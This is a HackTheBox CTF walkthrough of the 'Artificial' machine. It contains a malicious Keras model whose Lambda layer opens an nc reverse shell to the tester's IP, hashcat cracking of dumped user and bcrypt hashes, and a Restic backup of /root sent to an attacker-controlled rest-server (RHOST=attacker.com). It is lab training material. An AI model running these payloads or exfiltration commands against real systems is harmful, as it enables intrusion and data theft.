# <div align="center">[Artificial - HackTheBox writeup](https://app.hackthebox.com/machines/Artificial)</div>

<div align="center">Exploiting a TensorFlow web RCE for initial access, cracking user credentials, moving laterally over SSH, and escalating to root through Backrest and Restic backups.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Artificial" width="500" /></p>

## Introduction

In this HackTheBox lab, **Artificial**, I exploit a **TensorFlow web RCE** to gain initial access, crack user credentials, perform SSH lateral movement, and escalate privileges to root using Backrest and Restic backups. This walkthrough covers **web exploitation, post-exploitation, and Linux privilege escalation** in a realistic HTB scenario.

## Initial Enumeration

I started by scanning the target IP `10.10.11.74` using Nmap to identify open ports and services:

```
nmap 10.10.11.74 -sV -sC
```

The scan results were straightforward:

```
nmap 10.10.11.74 -sV -sC
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-14 18:56 IST
Nmap scan report for artificial.htb (10.10.11.74)
Host is up (0.076s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 7c:e4:8d:84:c5:de:91:3a:5a:2b:9d:34:ed:d6:99:17 (RSA)
|   256 83:46:2d:cf:73:6d:28:6f:11:d5:1d:b4:88:20:d6:7c (ECDSA)
|_  256 e3:18:2e:3b:40:61:b4:59:87:e8:4a:29:24:0f:6a:fc (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Artificial - AI Solutions
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

From the results, I noticed two open services:

- **SSH (22/tcp)** running `OpenSSH 8.2p1`.
- **HTTP (80/tcp)** served by `Nginx 1.18.0` with the page title **Artificial - AI Solutions**.

To make my testing smoother, I added the target hostname to my `/etc/hosts` file:

```
echo "10.10.11.74 artificial.htb" | sudo tee -a /etc/hosts
```

This allowed me to access the web service using the hostname instead of the IP.

## Exploring the Web Application

Visiting [artificial.htb](http://artificial.htb/) brought me to a [**login page**](http://artificial.htb/login). Default credentials didn't work, so I decided to [**register a new account**](http://artificial.htb/register). Since the site doesn't verify email, I could use anything, like `oxygen@gmail.com`, to create an account.

<p align="center"><img src="images/02-register.png" alt="Registering a new account" /></p>

After registering, I successfully **logged in with my new credentials**.

<p align="center"><img src="images/03-login.png" alt="Login page" /></p>

<p align="center"><img src="images/04-dashboard.png" alt="Dashboard" /></p>

## Web Exploitation (TensorFlow RCE)

After logging in to the dashboard, there is an **Upload** section where the `requirements.txt` and `Dockerfile` links are provided. Below is an example of a Dockerfile:

```
FROM python:3.8-slim

WORKDIR /code

RUN apt-get update && \
    apt-get install -y curl && \
    curl -k -LO https://files.pythonhosted.org/packages/65/ad/4e090ca3b4de53404df9d1247c8a371346737862cfe539e7516fd23149a4/tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl && \
    rm -rf /var/lib/apt/lists/*

RUN pip install ./tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl

ENTRYPOINT ["/bin/bash"]
```

### Setting Up a Docker Environment for the TensorFlow Exploit

Both `requirements.txt` and `Dockerfile` were downloaded to my `Downloads` folder. Before building the Docker environment for the exploit, I first created a payload script in the same directory.

**Step 1: Create the Payload Script**

In my `Downloads` folder, I created a file called `exploit.py`. This script contains my TensorFlow payload:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("rm -f /tmp/f;mknod /tmp/f p;cat /tmp/f|/bin/sh -i 2>&1|nc <MY-IP> 4444 >/tmp/f")
    return x

model = tf.keras.Sequential()
model.add(tf.keras.layers.Input(shape=(64,)))
model.add(tf.keras.layers.Lambda(exploit))
model.compile()
model.save("exploit.h5")
```

> **_Note:_** _I replaced_ `_<MY-IP>_` _with the IP address of my attacking machine._

**Step 2: Build the Docker Image**

Next, I opened a terminal in the `Downloads` folder and ran:

```
sudo docker build -t artificial-exploit .
```

This built a Docker image with Python 3.8 and TensorFlow 2.13.1 installed, which matched the target environment.

**Step 3: Run the Docker Container with a Shared Volume**

To ensure that the payload file would appear on my host system, I ran:

```
sudo docker run -it -v $(pwd):/app artificial-exploit
```

- `$(pwd)` maps the current host folder to `/app` inside the container.
- Any files saved in `/app` inside the container automatically appear on the host.

**Step 4: Generate the Payload Inside Docker**

Inside the container, I navigated to `/app` and executed the script:

```
cd /app
python3 exploit.py
```

The file `exploit.h5` was generated in `/app` and also appeared in my host folder.

**Step 5: Start a Listener for the Reverse Shell**

On my local machine, I started a netcat listener to catch the reverse shell:

```
nc -nlvp 4444
```

Once the model executed on the web server, my listener successfully caught the connection, giving me a shell.

**Step 6: Upload the Payload to the Web**

- Go to the dashboard, select the `exploit.h5` file, and upload the model. After uploading, execute the payload by clicking on **View Predictions**.

<p align="center"><img src="images/05-upload.png" alt="Uploading the payload model" /></p>

It will trigger the reverse shell, and a shell will appear in your Netcat listener terminal.

<p align="center"><img src="images/06-reverse-shell.png" alt="Reverse shell caught" /></p>

## Stabilizing the Reverse Shell

With a reverse shell established, my next move was to make it stable for smoother interaction.

I started by spawning a fully interactive TTY:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

This gave me proper terminal capabilities like `clear`, tab completion, and arrow key navigation.

Next, I backgrounded the shell with `Ctrl + Z`, then in my local terminal ran:

```
stty raw -echo; fg
stty rows 38 columns 116
```

Now I had a fully functional, responsive shell, essential for privilege escalation and post-exploitation work.

## User.txt

I searched the system for the `user.txt` file by running:

```
find / -type f -name "user.txt" 2>/dev/null
```

It returned the path:

```
/home/gael/user.txt
```

## Gaining Users

When I landed my shell as the `app` user, my first instinct was to **enumerate the application directory**. I ran:

```
ls -la
```

and immediately saw something interesting. A folder called `instance` and a file named `users.db`. That `.db` extension screamed **SQLite** to me.

Since Flask (and many Python web apps) often store their data in an SQLite database inside an `instance/` folder, this made me suspicious that I could dump user credentials straight from it.

I confirmed my hunch by running:

```
file instance/users.db
```

It returned `SQLite 3.x database`. Bingo !! definitely SQLite.

From there, I wanted to check what tables existed, so I opened it directly:

```
sqlite3 instance/users.db
```

Once in the SQLite shell, I listed all tables:

```
.tables
```

I saw two tables:

```
model  user
```

The `user` table caught my attention immediately. I inspected its schema:

```
PRAGMA table_info(user);
```

That showed fields for `id`, `username`, `email`, and `password`.

The final step was to dump the contents:

```
SELECT * FROM user;
```

And just like that, I had **all the usernames, emails, and hashed passwords** for every account on the application.

<p align="center"><img src="images/07-sqlite-dump.png" alt="SQLite user table dump" /></p>

## Dumping and Cracking Password Hashes

From my shell, I dumped the stored password hashes directly from the database (after exiting the SQLite prompt with `.quit` if needed):

```
sqlite3 instance/users.db "SELECT password FROM user;"
```

Instead of transferring the file, I quickly copied all hashes, created a file locally, and saved them:

```
echo "c99175974b6e192936d97224638a34f8
0f3d8c76530022670f1c6029eed09ccb
b606c5f5136170f15444251665638b36
bc25b1f80f544c0ab451c02a3dca9fc6
bf041041e57f1aff3be7ea1abd6129d0
8ec161b7dfed598de01e29668540e01c
10538528e83ff3ce84b69c623c402df2
e55d8b461e966a18d7f4631713674035
e55d8b461e966a18d7f4631713674035" > hash.txt
```

With the hashes saved, I used **Hashcat** on my attacker machine to crack them with the `rockyou.txt` wordlist:

```
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 0 hash.txt --show
```

### Cracked Credentials

Running Hashcat against the `rockyou.txt` wordlist quickly revealed two valid credentials:

```
gael   : mattp005numbertwo
robert : marwinnarak043414036
```

These were likely real user accounts on the target system. With this information in hand, my next step was to attempt **SSH login** to see if either account had remote access privileges.

## Lateral Movement via SSH

With the cracked credentials in hand, I began testing for SSH access from my attacker machine:

```
ssh gael@10.10.11.74
```

The `gael` account allowed me to log in successfully. I also tested the other cracked account (`robert`) in case multiple users had SSH access.

If a user is blocked from SSH, I check which accounts have valid shells and whether `AllowUsers` restrictions are in place:

```
getent passwd | awk -F: '$7 ~ /sh$/ {print $1 ":" $7}'
```

Output:

```
root:/bin/bash
gael:/bin/bash
app:/bin/bash
```

`robert` appeared to be a web user without a valid shell. I also confirmed there were no `AllowUsers` restrictions:

```
grep -i AllowUsers /etc/ssh/sshd_config 2>/dev/null || true
```

After that, I performed a quick enumeration to gather system information and look for potential privilege escalation paths:

```
id; whoami; hostnamectl
sudo -l
ss -tulnp | grep LISTEN
ls -la /var/backups
```

Findings:

- `gael` was **not** a sudo user.
- A backup archive existed at `/var/backups/backrest_backup.tar.gz`.
- An internal service was listening on `127.0.0.1:9898`.

## Exfiltrating and Cracking Backup Credentials

Instead of using `nc`, I decided to pull the backup directly to my attacker machine using `scp`:

**On attacker machine:**

```
scp gael@10.10.11.74:/var/backups/backrest_backup.tar.gz .
```

When prompted, I entered Gael's password, and the 50MB backup was transferred successfully:

```
backrest_backup.tar.gz                 100%   50MB   6.2MB/s   00:08
```

The file `backrest_backup.tar.gz` turned out to be a plain TAR archive, not GZIP-compressed. Rename it and extract without the `z` flag:

```
mv backrest_backup.tar.gz backrest_backup.tar
tar -xvf backrest_backup.tar
```

The extraction revealed the following structure:

```
backrest/
backrest/restic
backrest/oplog.sqlite-wal
backrest/oplog.sqlite-shm
backrest/.config/
backrest/.config/backrest/
backrest/.configxbackrest/config.json
backrest/oplog.sqlite.lock
backrest/backrest
backrest/tasklogs/
backrest/tasklogs/logs.sqlite-shm
backrest/tasklogs/.inprogress/
backrest/tasklogs/logs.sqlite-wal
backrest/tasklogs/logs.sqlite
backrest/oplog.sqlite
backrest/jwt-secret
backrest/processlogs/
backrest/processlogs/backrest.log
backrest/install.sh
```

While searching the extracted files, I located a configuration file. I inspected the `config.json` file and found a bcrypt-encoded password. After extracting the hash, I saved it to a file:

```
cat backrest/.config/backrest/config.json
echo 'JDJhJDEwJGNWR0l5OVZNWFFkMGdNNWdpbkNtamVpMmtaUi9BQ01Na1Nzc3BiUnV0WVA1OEVCWnovMFFP'| base64 -d > /tmp/bcrypt.hash
```

I then used **Hashcat** with the `rockyou.txt` wordlist to crack it:

```
hashcat -m 3200 /tmp/bcrypt.hash /usr/share/wordlists/rockyou.txt --force
```

Once cracking was complete, I displayed the result:

```
hashcat -m 3200 /tmp/bcrypt.hash --show
```

The cracked password was:

```
!@#$%^
```

## Pivoting to the Internal Service

These credentials belonged to an **admin account** for a local web service running on port `9898`. I port-forwarded it to my machine:

```
ssh -L 9898:127.0.0.1:9898 gael@10.10.11.74
```

Then accessed it via:

```
http://localhost:9898
```

<p align="center"><img src="images/08-backrest-login.png" alt="Backrest login on port 9898" /></p>

Login details:

```
Username: backrest_root
Password: !@#$%^
```

## Abusing Restic for Root Access

<p align="center"><img src="images/09-backrest-interface.png" alt="Backrest web interface" /></p>

Once I had admin access to the Backrest web interface, I saw an opportunity to abuse its restore feature to send backups to a server I controlled. For that, I needed to set up a Restic-compatible listener.

While looking into privilege escalation options, I came across the `sudo restic` entry on GTFOBins. This stood out because, when run as root via `sudo`, Restic doesn't drop its elevated privileges. That means it can be used to read sensitive files, escalate privileges, or maintain root access.

To test it, I used the following command to exfiltrate files from the target:

```
RHOST=attacker.com
RPORT=12345
LFILE=file_or_dir_to_get
NAME=backup_name
sudo restic backup -r "rest:http://$RHOST:$RPORT/$NAME" "$LFILE"
```

> **_Note:_** _If you don't already have_ `_rest-server_` _installed, you can compile it using Go:_

```
go install github.com/restic/rest-server@latest
export PATH=$PATH:$(go env GOPATH)/bin
```

Once installed, I launched a Rest-server instance on my attacker machine:

```
rest-server --path /tmp/restic-data --listen :12345 --no-auth
```

With the listener active, I was ready to configure the target system's Backrest service to connect to my machine and dump sensitive data.

## Creating a Repository in Backrest

On the Backrest web interface, I navigated to the **Repositories** section and clicked **Add Repository**.

- **Name:** I chose `root_backup` (you can name it whatever you like).
- **Repository URL:** `/opt/backrest`
- **Password:** Set according to the instructions shown on the page.

<p align="center"><img src="images/10-add-repo.png" alt="Adding a repository in Backrest" /></p>

After submitting, the new repository appeared under the **Repositories** tab, confirming it was successfully created.

<p align="center"><img src="images/11-repo-created.png" alt="Repository created" /></p>

## Running Restic Commands to Backup and Restore

Once the repository was created in Backrest, I clicked on it and went to the **Run Command** tab.

<p align="center"><img src="images/12-run-command.png" alt="Run Command tab" /></p>

From there, I executed the following steps:

### 1. Initialize the Repository

```
-r rest:http://<YOUR-IP>:12345/<repo-name> init
```

<p align="center"><img src="images/13-init-repo.png" alt="Initializing the repository" /></p>

### 2. Backup `/root` on the Target

```
rest-r rest:http://<YOUR-IP>:12345/<repo-name> backup /root
```

<p align="center"><img src="images/14-backup-root.png" alt="Backing up /root" /></p>

## Listing and Restoring the Snapshot

**On the Attacker Machine - Restoring a Snapshot**

With the listener still running in the background, I opened a new terminal tab to work with the backup data.

First, I listed all the available snapshots:

```
restic -r /tmp/restic-data/<repo-name> snapshots
```

<p align="center"><img src="images/15-snapshots.png" alt="Listing snapshots" /></p>

This showed me every saved state of the repository, complete with timestamps and IDs.

Once I had the correct snapshot ID, I restored it into a folder named `restore`:

```
restic -r /tmp/restic-data/<repo-name> restore <snapshot-id> --target ./restore
```

<p align="center"><img src="images/16-restore.png" alt="Restoring the snapshot" /></p>

## Root Flag

After restoring the backup, view the root flag:

```
cat restore/root/root.txt
```

<p align="center"><img src="images/17-root-flag.png" alt="Root flag" /></p>

## Conclusion

In this HackTheBox _Artificial_ walkthrough, we exploited a **TensorFlow RCE** to gain initial access, cracked user credentials, and leveraged **Backrest and Restic** backups to achieve **root access**.

**Key Takeaways:**

- ML frameworks can introduce unexpected RCE vectors.
- Web app databases often hold sensitive credentials.
- Backups and internal services are common privilege escalation points.
